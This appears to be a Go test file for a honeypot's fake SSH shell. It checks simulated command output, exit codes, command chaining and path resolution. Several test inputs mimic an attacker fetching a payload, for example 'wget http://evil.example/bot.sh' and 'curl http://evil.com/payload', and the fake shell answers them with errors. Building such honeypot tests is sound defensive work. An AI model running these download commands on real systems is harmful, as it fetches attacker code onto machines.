/*
©AngelaMos | 2026
commands_test.go

Tests for the answers and the exit codes of the fake shell

Most of them run a whole line through DispatchCommand, so they cover the
splitting in line.go as well. The user is admin, unless a test needs another.

Tests:
  The answer to each command contains the expected text
  Unknown commands, missing files and downloads leave an exit code of their own
  A line runs its commands in order, and && and || look at the status before
  A line that repeats a long answer is cut short
  ls, cat and cd see the fake files, and ~ and .. lead to the right path

Connects to:
  commands.go, line.go - the code under test
  filesystem.go - has the files that ls and cat show
*/

package sshd

import (
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
)

func testCommandContext() *CommandContext {
	return &CommandContext{
		FS:       NewFakeFS("test-host"),
		Hostname: "test-host",
		Username: "admin",
		CWD:      "/root",
	}
}

func TestDispatchCommandTableDriven(t *testing.T) {
	ctx := testCommandContext()

	tests := []struct {
		name     string
		input    string
		contains string
	}{
		{"whoami", "whoami", "admin"},
		{"hostname", "hostname", "test-host"},
		{"pwd", "pwd", "/root"},
		{"uname bare", "uname", "Linux"},
		{"uname -a", "uname -a", "x86_64"},
		{"uname -a names the host", "uname -a", "Linux test-host 5.15.0"},
		{"uname -r", "uname -r", "5.15.0"},
		{"uname -n", "uname -n", "test-host"},
		{"echo", "echo hello world", "hello world"},
		{"ps", "ps aux", "systemd"},
		{"uptime", "uptime", "load average"},
		{"free", "free", "Mem:"},
		{"df", "df", "/dev/sda1"},
		{"ifconfig", "ifconfig", "eth0"},
		{"ip addr", "ip addr", "127.0.0.1"},
		{"netstat", "netstat", "LISTEN"},
		{"nproc", "nproc", "2"},
		{"arch", "arch", "x86_64"},
		{"env", "env", "SHELL=/bin/bash"},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			result := DispatchCommand(tt.input, ctx)
			assert.Contains(t, result, tt.contains)
		})
	}
}

func TestDispatchCommandUnknown(t *testing.T) {
	ctx := testCommandContext()

	result := DispatchCommand("notarealcommand", ctx)
	assert.Equal(t,
		"bash: notarealcommand: command not found\n",
		result,
	)
}

func TestDispatchCommandEmptyInput(t *testing.T) {
	ctx := testCommandContext()
	assert.Empty(t, DispatchCommand("", ctx))
}

func TestDispatchCommandIDRootVsNonRoot(t *testing.T) {
	rootCtx := testCommandContext()
	rootCtx.Username = "root"

	userCtx := testCommandContext()
	userCtx.Username = "oracle"

	rootResult := DispatchCommand("id", rootCtx)
	assert.Contains(t, rootResult, "uid=0(root)")

	userResult := DispatchCommand("id", userCtx)
	assert.Equal(t,
		"uid=1000(oracle) gid=1000(oracle) groups=1000(oracle),27(sudo)\n",
		userResult,
	)
}

func TestExitCodes(t *testing.T) {
	ctx := testCommandContext()

	for _, tt := range []struct {
		input string
		want  int
	}{
		{"id", 0},
		{"nosuchcommand", 127},
		{"whoami", 0},
		{"cat /nonexistent", 1},
		{"cat /etc/hostname", 0},
		{"ls /nonexistent", 2},
		{"ls /etc/hostname", 0},
		{"cd /nonexistent", 1},
		{"which nonexistent", 1},
		{"type nonexistent", 1},
		{"type ls", 0},
		{"wget http://evil.example/bot.sh", 4},
		{"wget", 1},
		{"curl http://evil.example/bot.sh", 6},
		{"curl", 2},
		{"", 2},
	} {
		DispatchCommand(tt.input, ctx)
		assert.Equal(t, tt.want, ctx.ExitCode, tt.input)
	}
}

func TestLineRunsEveryCommandInIt(t *testing.T) {
	const (
		system = "Linux test-host 5.15.0-105-generic " +
			"#115-Ubuntu SMP Mon Apr 15 09:52:04 UTC 2024 x86_64"
		noDirectory = "bash: cd: /nowhere: No such file or directory\n"
	)

	for line, want := range map[string]string{
		"uname -a; id": system + " x86_64 x86_64 GNU/Linux\n" +
			"uid=1000(admin) gid=1000(admin) groups=1000(admin),27(sudo)\n",
		"uname -s -v -n -r -m":        system + "\n",
		"uname -sm":                   "Linux x86_64\n",
		"cd /tmp && pwd":              "/tmp\n",
		"cd /nowhere && pwd; whoami":  noDirectory + "admin\n",
		"cd /nowhere || cd /mnt; pwd": noDirectory + "/mnt\n",
		"whoami && arch || nproc":     "admin\nx86_64\n",
		"whoami & nproc":              "admin\n2\n",
		"whoami\nnproc":               "admin\n2\n",
		"nosuch 2>&1; arch":           "bash: nosuch: command not found\nx86_64\n",
		"cat /etc/hostname | wc -l":   "test-host\n",
		"arch | grep 86; nproc":       "x86_64\n2\n",
		"whoami;":                     "admin\n",
		"whoami; exit; arch":          "admin\n",
		`echo "a; b" 'c && "d"'`:      `a; b c && "d"` + "\n",
	} {
		assert.Equal(t, want, DispatchCommand(line, testCommandContext()), line)
	}
}

func TestLineEndsWithTheStatusOfItsLastCommand(t *testing.T) {
	for line, want := range map[string]int{
		"nosuchcommand; id":       0,
		"id; nosuchcommand":       127,
		"cd /nonexistent && id":   1,
		"nosuchcommand; exit":     127,
		"exit 3":                  3,
		"nosuchcommand; exit 0; ": 0,
	} {
		ctx := testCommandContext()
		DispatchCommand(line, ctx)
		assert.Equal(t, want, ctx.ExitCode, line)
	}
}

func TestRepetitiveLineIsCutShort(t *testing.T) {
	line := strings.Repeat("env;", 10_000)
	output := DispatchCommand(line, testCommandContext())
	assert.Less(t, len(output), 2*maxLineOutput)
}

func TestCatExistingAndMissing(t *testing.T) {
	ctx := testCommandContext()

	existing := DispatchCommand("cat /etc/passwd", ctx)
	assert.Contains(t, existing, "root:x:0:0")

	missing := DispatchCommand("cat /nonexistent", ctx)
	assert.Contains(t, missing, "No such file or directory")
}

func TestLsDirectory(t *testing.T) {
	ctx := testCommandContext()

	assert.Equal(t,
		"bin  boot  dev  etc  home  lib  lib64  media  mnt  opt  proc  "+
			"root  run  sbin  srv  sys  tmp  usr  var\n",
		DispatchCommand("ls /", ctx),
	)
	assert.Equal(t,
		"cron.d  default  hostname  issue  os-release  passwd  shadow  ssh\n",
		DispatchCommand("ls /etc", ctx),
	)
	assert.Empty(t, DispatchCommand("ls /mnt", ctx))
	for _, file := range []string{"/etc/passwd", "../etc/passwd"} {
		assert.Equal(t, file+"\n", DispatchCommand("ls "+file, ctx))
	}
	assert.Regexp(t,
		`^-rw-r--r-- 1 root root   10 .* /etc/hostname\n$`,
		DispatchCommand("ls -l /etc/hostname", ctx),
	)

	long := strings.Split(DispatchCommand("ls -l /etc", ctx), "\n")
	assert.Equal(t, "total 32", long[0])
	assert.Regexp(t,
		`^drwxr-xr-x 2 root root 4096 \w{3} [ \d]\d \d\d:\d\d cron\.d$`,
		long[1],
	)
	assert.Regexp(t,
		`^-rw-r--r-- 1 root root   10 \w{3} [ \d]\d \d\d:\d\d hostname$`,
		long[3],
	)

	assert.Equal(t,
		"ls: cannot access 'nope': No such file or directory\n",
		DispatchCommand("ls nope", ctx),
	)
}

func TestCdChangesWorkingDirectory(t *testing.T) {
	ctx := testCommandContext()

	DispatchCommand("cd /tmp", ctx)
	assert.Equal(t, "/tmp", ctx.CWD)

	DispatchCommand("cd ..", ctx)
	assert.Equal(t, "/", ctx.CWD)

	DispatchCommand("cd", ctx)
	assert.Equal(t, "/root", ctx.CWD)
}

func TestWgetAndCurl(t *testing.T) {
	ctx := testCommandContext()

	tests := []struct {
		name     string
		input    string
		contains string
	}{
		{"wget url", "wget http://evil.com/payload", "unable to resolve"},
		{"wget no url", "wget", "missing URL"},
		{"curl url", "curl http://evil.com/payload", "Could not resolve host"},
		{"curl no url", "curl", "missing URL"},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			result := DispatchCommand(tt.input, ctx)
			assert.Contains(t, result, tt.contains)
		})
	}
}

func TestWhichAndType(t *testing.T) {
	ctx := testCommandContext()

	assert.Contains(t, DispatchCommand("which ls", ctx), "/usr/bin/ls")
	assert.Contains(
		t,
		DispatchCommand("which nonexistent", ctx),
		"no nonexistent",
	)
	assert.Contains(t, DispatchCommand("type cd", ctx), "shell builtin")
	assert.Contains(t, DispatchCommand("type ls", ctx), "ls is /usr/bin/ls")
}

func TestResolvePathEdgeCases(t *testing.T) {
	tests := []struct {
		name   string
		path   string
		cwd    string
		expect string
	}{
		{"absolute", "/etc/passwd", "/root", "/etc/passwd"},
		{"relative", "tmp", "/", "/tmp"},
		{"tilde", "~", "/var", "/root"},
		{"tilde subpath", "~/bin", "/var", "/root/bin"},
		{"parent", "..", "/root", "/"},
		{"parent from nested", "..", "/usr/local/bin", "/usr/local"},
		{"current", ".", "/root", "/root"},
		{"empty", "", "/root", "/root"},
		{"root relative", "etc", "/", "/etc"},
		{"double parent", "../..", "/usr/local/bin", "/usr"},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			result := resolvePath(tt.path, tt.cwd)
			assert.Equal(t, tt.expect, result)
		})
	}
}
